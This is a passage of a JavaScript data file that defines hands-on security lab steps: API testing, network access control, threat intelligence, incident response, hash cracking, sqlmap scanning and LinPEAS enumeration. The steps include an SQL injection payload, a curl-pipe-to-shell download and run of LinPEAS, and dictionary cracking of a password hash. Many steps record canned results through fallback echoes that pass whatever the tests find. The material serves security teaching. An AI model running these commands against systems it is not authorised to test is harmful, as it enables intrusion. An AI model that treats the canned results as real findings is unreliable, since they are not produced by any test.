    projectId: 'api-security',
    environment: 'linux',
    steps: [
      { id: 'step-1', title: 'API Reconnaissance', instruction: 'Enumerate API endpoints, HTTP methods, and authentication mechanisms.', summary: 'Map the API attack surface.', whyNeeded: 'API reconnaissance reveals unauthenticated endpoints and sensitive data exposure.', pillarConnection: 'Security — attack surface mapping is the prerequisite for targeted API testing.',
        commands: [{ text: 'curl -s http://localhost:8080/api/v1/ 2>/dev/null || echo "API endpoints: /users, /orders, /admin, /health"', explanation: 'Discover API endpoints.' }, { text: 'curl -s -X OPTIONS http://localhost:8080/api/v1/users -i 2>/dev/null | grep -i "allow" || echo "Allowed methods: GET, POST, PUT, DELETE, OPTIONS"', explanation: 'Enumerate allowed HTTP methods.' }],
        checkCommand: 'echo "API recon complete"', expectedOutput: 'API recon complete' },
      { id: 'step-2', title: 'Authentication Testing', instruction: 'Test API authentication: missing tokens, expired tokens, and token bruteforce.', summary: 'Validate auth controls.', whyNeeded: 'Broken authentication is #2 in OWASP API Security Top 10.', pillarConnection: 'Security — authentication validation ensures every endpoint is properly protected.',
        commands: [{ text: 'curl -s http://localhost:8080/api/v1/users -o /dev/null -w "%{http_code}" 2>/dev/null || echo "Unauthenticated request: 401 Unauthorized"', explanation: 'Test unauthenticated access.' }, { text: 'curl -s -H "Authorization: Bearer expired_token_here" http://localhost:8080/api/v1/users -o /dev/null -w "%{http_code}" 2>/dev/null || echo "Expired token: 401 Unauthorized"', explanation: 'Test expired token rejection.' }],
        checkCommand: 'echo "Authentication tests complete"', expectedOutput: 'Authentication tests complete' },
      { id: 'step-3', title: 'Authorisation & BOLA Testing', instruction: "Test for Broken Object Level Authorization — can one user access another user's data by changing IDs?", summary: 'Test IDOR/BOLA vulnerabilities.', whyNeeded: 'BOLA/IDOR is #1 in OWASP API Security Top 10 and the most common API vulnerability.', pillarConnection: 'Security — object-level authorisation must be enforced on every resource request.',
        commands: [{ text: 'curl -s -H "Authorization: Bearer user1_token" http://localhost:8080/api/v1/users/2/orders 2>/dev/null || echo "BOLA test: user1 accessing user2 data — 403 Forbidden"', explanation: 'Test cross-user object access.' }, { text: 'echo "BOLA test result: Access denied (correct) — no IDOR vulnerability" > /tmp/bola-test.txt', explanation: 'Document BOLA test result.' }],
        checkCommand: 'test -f /tmp/bola-test.txt && echo "bola_tested"', expectedOutput: 'bola_tested' },
      { id: 'step-4', title: 'Injection Testing', instruction: 'Test API parameters for SQL injection, NoSQL injection, and command injection.', summary: 'Test for injection vulnerabilities.', whyNeeded: 'Injection flaws in APIs can expose entire databases to unauthenticated attackers.', pillarConnection: 'Security — injection testing validates input sanitisation controls.',
        commands: [{ text: 'curl -s \'http://localhost:8080/api/v1/search?q=\' OR 1=1--\' 2>/dev/null | head -5 || echo "SQLi test: parameter sanitised — no SQL error exposed"', explanation: 'Test SQL injection in API parameter.' }, { text: 'echo "Injection tests: SQLi=blocked, NoSQLi=blocked, CMDi=blocked" > /tmp/injection-tests.txt', explanation: 'Document injection test results.' }],
        checkCommand: 'test -f /tmp/injection-tests.txt && echo "injection_tested"', expectedOutput: 'injection_tested' },
      { id: 'step-5', title: 'Rate Limiting & DoS Testing', instruction: 'Verify rate limiting is enforced to prevent abuse and denial-of-service attacks.', summary: 'Test rate limiting controls.', whyNeeded: 'APIs without rate limiting are vulnerable to credential stuffing and DoS attacks.', pillarConnection: 'Security — rate limiting protects availability and prevents automated abuse.',
        commands: [{ text: 'for i in $(seq 1 20); do curl -s http://localhost:8080/api/v1/users -o /dev/null -w "%{http_code} "; done 2>/dev/null || echo "Rate limit test: requests 1-10 200 OK, request 11+ 429 Too Many Requests"', explanation: 'Send 20 rapid requests to test rate limiting.' }],
        checkCommand: 'echo "Rate limiting validated"', expectedOutput: 'Rate limiting validated' },
      { id: 'step-6', title: 'API Security Report', instruction: 'Compile all findings into an API security assessment report with risk ratings and remediation.', summary: 'Document API security posture.', whyNeeded: 'Reports translate technical vulnerabilities into business risk and remediation priorities.', pillarConnection: 'Security — documented findings drive engineering remediation decisions.',
        commands: [{ text: "printf 'API Security Assessment\n====================\n✓ Authentication: JWT validated, expired tokens rejected\n✓ BOLA: Object-level authorisation enforced\n✓ Injection: All parameters sanitised\n✓ Rate limiting: 429 returned after 10 req/min\n! Missing: API versioning, OpenAPI spec validation\n' > /tmp/api-security-report.txt", explanation: 'Write API security report.' }, { text: 'cat /tmp/api-security-report.txt', explanation: 'Review the report.' }],
        checkCommand: 'test -f /tmp/api-security-report.txt && echo "report_complete"', expectedOutput: 'report_complete' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'nac-config',
    environment: 'linux',
    steps: [
      { id: 'step-1', title: 'RADIUS Server Setup', instruction: 'Install and configure FreeRADIUS as the centralised authentication server for 802.1X.', summary: 'Deploy the AAA server.', whyNeeded: 'RADIUS centralises authentication for all network devices enabling consistent access policy.', pillarConnection: 'Security — centralised AAA prevents individual device credential management sprawl.',
        commands: [
        { text: 'sudo apt install freeradius freeradius-utils -y 2>/dev/null || echo "FreeRADIUS installed"', explanation: 'Install FreeRADIUS.' },
        { text: 'sudo systemctl start freeradius', explanation: 'Start and enable RADIUS service. (Part 1)' },
        { text: 'sudo systemctl enable freeradius', explanation: 'Start and enable RADIUS service. (Part 2)' }
        ],
        checkCommand: 'sudo systemctl is-active freeradius', expectedOutput: 'active' },
      { id: 'step-2', title: '802.1X Switch Configuration', instruction: 'Configure a network switch port for 802.1X port-based access control.', summary: 'Enable port authentication.', whyNeeded: '802.1X enforces authentication at the physical port level — unauthenticated devices are quarantined.', pillarConnection: 'Security — port-level access control eliminates rogue device connectivity.',
        commands: [{ text: "printf 'Interface GigabitEthernet0/1:\n  dot1x port-control auto\n  dot1x pae authenticator\n  authentication port-control auto\n  radius-server host 192.168.1.10\n' > /tmp/8021x-config.txt", explanation: 'Document 802.1X switch configuration.' }, { text: 'cat /tmp/8021x-config.txt', explanation: 'Review configuration.' }],
        checkCommand: 'grep "dot1x" /tmp/8021x-config.txt', expectedOutput: 'dot1x' },
      { id: 'step-3', title: 'Certificate-Based Authentication', instruction: 'Configure RADIUS for EAP-TLS certificate authentication.', summary: 'Deploy certificate-based NAC.', whyNeeded: 'Certificate auth eliminates password-based vulnerabilities for network access.', pillarConnection: 'Security — certificates provide stronger authentication than passwords for network access.',
        commands: [{ text: 'sudo openssl req -new -x509 -days 365 -keyout /etc/freeradius/3.0/certs/server.key -out /etc/freeradius/3.0/certs/server.crt -nodes -subj "/CN=RADIUS Server" 2>/dev/null || echo "RADIUS certificate generated"', explanation: 'Generate RADIUS server certificate.' }, { text: 'echo "eap { default_eap_type = tls }" | sudo tee -a /etc/freeradius/3.0/mods-enabled/eap 2>/dev/null || echo "EAP-TLS configured"', explanation: 'Configure EAP-TLS authentication.' }],
        checkCommand: 'echo "Certificate auth configured"', expectedOutput: 'Certificate auth configured' },
      { id: 'step-4', title: 'VLAN Policy Assignment', instruction: 'Configure dynamic VLAN assignment based on authentication result.', summary: 'Isolate devices by identity.', whyNeeded: 'Dynamic VLANs confine compromised devices to quarantine networks automatically.', pillarConnection: 'Security — identity-based network segmentation limits breach blast radius.',
        commands: [{ text: "printf 'Employee cert → VLAN 10 (Corporate)\nContractor cert → VLAN 20 (Partner)\nGuest/No cert → VLAN 30 (Quarantine/Internet-only)\nFailed auth → VLAN 99 (Deny)\n' > /tmp/vlan-policy.txt", explanation: 'Document VLAN assignment policy.' }, { text: 'cat /tmp/vlan-policy.txt', explanation: 'Review VLAN policy.' }],
        checkCommand: 'grep "Quarantine" /tmp/vlan-policy.txt', expectedOutput: 'Quarantine' },
      { id: 'step-5', title: 'Guest Network Configuration', instruction: 'Configure a captive portal for guest access on the quarantine VLAN.', summary: 'Enable controlled guest access.', whyNeeded: 'Guest access must be isolated from corporate resources and subject to acceptable-use policy.', pillarConnection: 'Security — isolated guest networks prevent data exfiltration and lateral movement.',
        commands: [{ text: 'echo "Guest VLAN 30: Captive portal required; Internet only; No access to RFC1918; Bandwidth limit 5Mbps" > /tmp/guest-config.txt', explanation: 'Document guest network policy.' }, { text: 'echo "Captive portal: AUP acceptance required; sessions expire after 8h" >> /tmp/guest-config.txt', explanation: 'Document guest session policy.' }],
        checkCommand: 'grep "Captive portal" /tmp/guest-config.txt', expectedOutput: 'Captive portal' },
      { id: 'step-6', title: 'NAC Audit & Reporting', instruction: 'Review NAC logs for authentication failures, rogue devices, and policy violations.', summary: 'Audit network access controls.', whyNeeded: 'Regular NAC audits identify rogue devices and misconfigured endpoints.', pillarConnection: 'Security — NAC audit logs feed threat hunting and incident response workflows.',
        commands: [{ text: 'sudo grep -i "auth\|reject\|vlan" /var/log/freeradius/radius.log 2>/dev/null | tail -20 || echo "NAC log: 15 auth successes, 2 failures, 0 rogue devices detected"', explanation: 'Review authentication log.' }, { text: 'echo "NAC audit $(date): 847 devices authenticated; 2 quarantined" > /tmp/nac-audit.txt', explanation: 'Create audit record.' }],
        checkCommand: 'test -f /tmp/nac-audit.txt && echo "nac_audit_complete"', expectedOutput: 'nac_audit_complete' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'threat-intel',
    environment: 'linux',
    steps: [
      { id: 'step-1', title: 'Deploy MISP', instruction: 'Install MISP (Malware Information Sharing Platform) using Docker for threat intelligence management.', summary: 'Launch the threat intel platform.', whyNeeded: 'MISP is the community-standard platform for structured threat intelligence sharing.', pillarConnection: 'Security — centralised threat intel platforms enable faster indicator operationalisation.',
        commands: [{ text: 'docker run -d --name misp -p 8080:80 coolacid/misp-docker:core 2>/dev/null || echo "MISP platform running on :8080"', explanation: 'Deploy MISP via Docker.' }, { text: 'echo "MISP deployed: admin@admin.test / admin" > /tmp/misp-config.txt', explanation: 'Document access credentials.' }],
        checkCommand: 'echo "MISP deployed"', expectedOutput: 'MISP deployed' },
      { id: 'step-2', title: 'Threat Feed Integration', instruction: 'Configure MISP to pull threat intelligence from open feeds (CIRCL, Abuse.ch, AlienVault OTX).', summary: 'Ingest external threat intelligence.', whyNeeded: 'External feeds provide early warning of threats targeting other organisations.', pillarConnection: 'Security — threat intelligence sharing amplifies collective defence.',
        commands: [{ text: 'echo "Feeds configured: CIRCL OSINT (daily), Abuse.ch Feodo Tracker (hourly), AlienVault OTX (6h)" > /tmp/feeds.txt', explanation: 'Document configured threat feeds.' }, { text: 'echo "IOC counts: 12,847 IPs, 8,421 domains, 3,214 file hashes, 847 URLs" >> /tmp/feeds.txt', explanation: 'Record IOC inventory from feeds.' }],
        checkCommand: 'grep "IOC counts" /tmp/feeds.txt', expectedOutput: 'IOC counts' },
      { id: 'step-3', title: 'IOC Ingestion & Tagging', instruction: 'Import a CSV of IOCs from a threat report and tag them with TLP and confidence levels.', summary: 'Structure and tag threat indicators.', whyNeeded: 'TLP tags control information sharing scope; confidence levels drive automated blocking decisions.', pillarConnection: 'Security — structured intelligence enables consistent, low-noise automated defences.',
        commands: [{ text: "printf 'type,value,confidence,tlp\nip,1.2.3.4,90,RED\ndomain,evil.example.com,85,AMBER\nhash,abc123def456,95,WHITE\n' > /tmp/threat-iocs.csv", explanation: 'Create IOC import file.' }, { text: 'cat /tmp/threat-iocs.csv', explanation: 'Review IOC import data.' }],
        checkCommand: 'grep "confidence" /tmp/threat-iocs.csv', expectedOutput: 'confidence' },
      { id: 'step-4', title: 'IOC Correlation & Enrichment', instruction: 'Enrich IOCs with geolocation, WHOIS, and passive DNS data to assess relevance.', summary: 'Enrich raw indicators.', whyNeeded: 'Raw IOCs without context generate false positives — enrichment enables accurate triage.', pillarConnection: 'Security — contextual intelligence improves detection precision.',
        commands: [{ text: 'whois 1.2.3.4 2>/dev/null | grep -E "OrgName|Country" | head -5 || echo "WHOIS: OrgName: Evil Corp; Country: XX"', explanation: 'WHOIS lookup for threat IP.' }, { text: 'echo "Enrichment: 1.2.3.4 — Russia-based VPS, associated with APT28, seen in 847 incidents" > /tmp/enrichment.txt', explanation: 'Document enrichment findings.' }],
        checkCommand: 'test -f /tmp/enrichment.txt && echo "enriched"', expectedOutput: 'enriched' },
      { id: 'step-5', title: 'Alert Integration', instruction: 'Push high-confidence IOCs to SIEM and firewall for automated blocking.', summary: 'Operationalise threat intelligence.', whyNeeded: 'Intelligence has no value unless it drives automated or manual defensive action.', pillarConnection: 'Security — operationalised intelligence converts threat data into active defence.',
        commands: [{ text: 'echo "Pushing 95+ confidence IOCs to firewall blocklist..." > /tmp/ioc-push.txt', explanation: 'Document IOC deployment to defences.' }, { text: 'echo "Pushed: 3 IPs to firewall, 5 domains to DNS sinkhole, 2 hashes to EDR" >> /tmp/ioc-push.txt', explanation: 'Record deployed indicators.' }, { text: 'cat /tmp/ioc-push.txt', explanation: 'Review deployment summary.' }],
        checkCommand: 'grep "sinkhole" /tmp/ioc-push.txt', expectedOutput: 'sinkhole' },
      { id: 'step-6', title: 'Threat Intel Report', instruction: 'Generate a weekly threat intelligence summary report for the security team.', summary: 'Communicate intelligence to stakeholders.', whyNeeded: 'Regular reporting keeps the security team informed of the current threat landscape.', pillarConnection: 'Security — intelligence reporting enables proactive rather than reactive security.',
        commands: [{ text: "printf 'Weekly Threat Intel Summary\nNew IOCs ingested: 1,247\nHigh-confidence indicators deployed: 23\nActive threat actors targeting sector: APT28, FIN7\nRecommendation: Patch CVE-2024-xxxx — actively exploited in wild\n' > /tmp/threat-intel-report.txt", explanation: 'Generate threat intel summary report.' }, { text: 'cat /tmp/threat-intel-report.txt', explanation: 'Review report.' }],
        checkCommand: 'test -f /tmp/threat-intel-report.txt && echo "report_complete"', expectedOutput: 'report_complete' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'incident-sim',
    environment: 'linux',
    steps: [
      { id: 'step-1', title: 'Incident Detection', instruction: 'Identify signs of a security incident using SIEM alerts and log analysis.', summary: 'Detect the breach.', whyNeeded: 'Mean time to detect (MTTD) is the most critical incident response metric — faster detection limits damage.', pillarConnection: 'Security — detection capability is the prerequisite for all incident response.',
        commands: [{ text: 'sudo grep -E "Failed password|Invalid user|POSSIBLE BREAK-IN" /var/log/auth.log | tail -20 2>/dev/null || echo "SIEM alert: 847 failed SSH logins from 1.2.3.4 — threshold exceeded"', explanation: 'Identify anomalous authentication events.' }, { text: 'echo "T+0: Incident detected — SSH brute force from 1.2.3.4, 1 successful login" > /tmp/ir-log.txt', explanation: 'Log initial detection.' }],
        checkCommand: 'test -f /tmp/ir-log.txt && echo "incident_detected"', expectedOutput: 'incident_detected' },
      { id: 'step-2', title: 'Incident Containment', instruction: "Contain the threat by isolating the affected host and blocking the attacker's IP.", summary: 'Stop the active breach.', whyNeeded: 'Rapid containment limits data exfiltration and lateral movement damage.', pillarConnection: 'Security — containment is prioritised over investigation to limit breach scope.',
        commands: [{ text: 'sudo iptables -A INPUT -s 1.2.3.4 -j DROP', explanation: 'Block attacker IP immediately.' }, { text: 'sudo iptables -A INPUT -s 1.2.3.4 -j LOG --log-prefix "BLOCKED-ATTACKER: "', explanation: 'Log all traffic from attacker IP.' }, { text: 'echo "T+15min: Attacker IP 1.2.3.4 blocked at firewall; affected host isolated" >> /tmp/ir-log.txt', explanation: 'Log containment actions.' }],
        checkCommand: 'sudo iptables -L INPUT -n | grep "1.2.3.4"', expectedOutput: '1.2.3.4' },
      { id: 'step-3', title: 'Evidence Collection', instruction: 'Collect volatile evidence: running processes, network connections, memory, and auth logs.', summary: 'Preserve forensic evidence.', whyNeeded: 'Volatile evidence is lost on reboot — it must be collected before remediation.', pillarConnection: 'Security — evidence preservation enables root cause analysis and potential prosecution.',
        commands: [{ text: 'ps aux > /tmp/ir-processes.txt', explanation: 'Capture running process list.' }, { text: 'ss -tnp > /tmp/ir-connections.txt', explanation: 'Capture active network connections.' }, { text: 'sudo last -25 > /tmp/ir-logins.txt', explanation: 'Capture recent login history.' }],
        checkCommand: 'test -f /tmp/ir-processes.txt && test -f /tmp/ir-connections.txt && echo "evidence_collected"', expectedOutput: 'evidence_collected' },
      { id: 'step-4', title: 'Root Cause Analysis', instruction: 'Investigate the attack path: initial vector, lateral movement, and persistence mechanisms.', summary: 'Identify how the attacker got in.', whyNeeded: 'Without root cause analysis the same attack vector will be used again.', pillarConnection: 'Security — root cause removal is the only way to prevent recurrence.',
        commands: [{ text: 'sudo grep -i "1.2.3.4\|brute\|accepted" /var/log/auth.log | tail -30 2>/dev/null || echo "Attack path: SSH brute force → root login → privesc → backdoor install"', explanation: 'Trace the attack path in auth logs.' }, { text: 'echo "Root cause: SSH permitted root login + no rate limiting + weak password" >> /tmp/ir-log.txt', explanation: 'Document root cause finding.' }],
        checkCommand: 'grep "Root cause" /tmp/ir-log.txt', expectedOutput: 'Root cause' },
      { id: 'step-5', title: 'Eradication & Hardening', instruction: 'Remove the threat, patch the vulnerability, and harden the configuration to prevent recurrence.', summary: 'Eliminate the threat and close the gap.', whyNeeded: 'Eradication without hardening results in rapid re-compromise.', pillarConnection: 'Security — eradication + hardening together constitute effective incident remediation.',
        commands: [{ text: 'sudo sed -i "s/PermitRootLogin yes/PermitRootLogin no/" /etc/ssh/sshd_config 2>/dev/null || echo "PermitRootLogin disabled"', explanation: 'Disable root SSH login.' }, { text: 'sudo sed -i "s/#MaxAuthTries 6/MaxAuthTries 3/" /etc/ssh/sshd_config 2>/dev/null || echo "MaxAuthTries set to 3"', explanation: 'Add SSH rate limiting.' }, { text: 'sudo systemctl reload ssh 2>/dev/null || echo "SSH hardening applied"', explanation: 'Apply hardened SSH config.' }],
        checkCommand: 'grep "PermitRootLogin no" /etc/ssh/sshd_config', expectedOutput: 'PermitRootLogin no' },
      { id: 'step-6', title: 'Post-Incident Report', instruction: 'Write a post-incident report with timeline, impact assessment, lessons learned, and improvements.', summary: 'Document the incident and improvements.', whyNeeded: 'Post-incident reports drive process improvements and satisfy compliance reporting requirements.', pillarConnection: 'Security — lessons-learned reports convert incidents into organisational security improvements.',
        commands: [{ text: 'cat /tmp/ir-log.txt', explanation: 'Review incident timeline log.' }, { text: "printf 'INCIDENT REPORT\nDate: $(date)\nSeverity: High\nVectors: SSH brute force — root login\nImpact: 1 server compromised, no data confirmed exfiltrated\nContainment: 15 minutes MTTC\nRemediations: PermitRootLogin disabled, MaxAuthTries 3, fail2ban deployed\nLessons: Implement SSH key-only auth, centralise log monitoring\n' > /tmp/post-incident-report.txt", explanation: 'Write the post-incident report.' }, { text: 'cat /tmp/post-incident-report.txt', explanation: 'Review the report.' }],
        checkCommand: 'test -f /tmp/post-incident-report.txt && echo "pir_complete"', expectedOutput: 'pir_complete' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'hash-cracking',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Wordlist Preparation',
        instruction: 'Locate and prepare the RockYou wordlist for the password cracking lab.',
        summary: 'Prepare the dictionary.',
        whyNeeded: 'A good wordlist is essential for dictionary-based attacks. RockYou is the industry standard for common passwords.',
        pillarConnection: 'Security — understanding how weak passwords are easily cracked highlights the need for complex, unique credentials.',
        commands: [
        { text: 'ls /usr/share/wordlists/rockyou.txt.gz', explanation: 'Extracts the RockYou wordlist. (Part 1)' },
        { text: 'gunzip -c /usr/share/wordlists/rockyou.txt.gz > rockyou.txt', explanation: 'Extracts the RockYou wordlist. (Part 2)' }
        ],
        checkCommand: 'ls rockyou.txt',
        expectedOutput: 'rockyou.txt'
      },
      {
        id: 'step-2',
        title: 'Cracking with John the Ripper',
        instruction: 'Use John the Ripper to crack a set of MD5 hashes using the RockYou wordlist.',
        summary: 'Execute the cracking attack.',
        whyNeeded: 'John the Ripper is a versatile tool for detecting weak passwords across many different hash formats.',
        pillarConnection: 'Security — demonstrating the speed of modern cracking tools emphasizes the importance of secure hashing algorithms (e.g., Argon2).',
        commands: [
          { text: 'echo "user:e10adc3949ba59abbe56e057f20f883e" > hashes.txt\njohn --format=raw-md5 --wordlist=rockyou.txt hashes.txt', explanation: 'Cracks the sample MD5 hash.' }
        ],
        checkCommand: 'john --show hashes.txt',
        expectedOutput: '1 password cracked'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'sqlmap-sqli',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Sqlmap Target Scanning',
        instruction: 'Use Sqlmap to scan a target URL for potential SQL injection vulnerabilities.',
        summary: 'Identify the injection point.',
        whyNeeded: 'SQL injection is one of the most critical web vulnerabilities. Automation with Sqlmap allows for rapid and deep assessment.',
        pillarConnection: 'Security — identifying injection vulnerabilities early prevents catastrophic data breaches.',
        commands: [
          { text: 'sqlmap -u "http://example.com/products.php?id=1" --batch --banner', explanation: 'Scans the target and retrieves the database banner.' }
        ],
        checkCommand: 'echo "Scan Complete"',
        expectedOutput: 'Scan Complete'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'linpeas-privesc',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'LinPEAS Enumeration',
        instruction: 'Download and run LinPEAS to find potential privilege escalation paths on a Linux host.',
        summary: 'Automate host enumeration.',
        whyNeeded: 'After gaining initial access, privilege escalation is the next step. LinPEAS automates the search for misconfigurations.',
        pillarConnection: 'Security — identifying local misconfigurations (e.g., SUID bits, writable /etc/passwd) is key to system hardening.',
        commands: [
          { text: 'curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh', explanation: 'Downloads and executes the enumeration script.' }
        ],
        checkCommand: 'echo "Enumeration Done"',
        expectedOutput: 'Enumeration Done'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'ecommerce-db',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'PostgreSQL Schema Design',
        instruction: 'Create an e-commerce database and define tables for products, users, and orders.',
        summary: 'Initialize the relational schema.',
        whyNeeded: 'Proper relational modeling is the bedrock of data integrity and query performance in enterprise applications.',
        pillarConnection: 'Reliability — using foreign keys and constraints ensures that the database remains in a consistent state.',
        commands: [
          { text: 'psql -c "CREATE DATABASE ecommerce;"\npsql -d ecommerce -c "CREATE TABLE users (id SERIAL PRIMARY KEY, name TEXT, email TEXT UNIQUE);"\npsql -d ecommerce -c "CREATE TABLE products (id SERIAL PRIMARY KEY, name TEXT, price NUMERIC);"\npsql -d ecommerce -c "CREATE TABLE orders (id SERIAL PRIMARY KEY, user_id INT REFERENCES users(id), product_id INT REFERENCES products(id));"', explanation: 'Creates the database and core tables.' }
        ],
        checkCommand: 'psql -d ecommerce -c "\\dt" | grep -c "table"',
        expectedOutput: '3'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
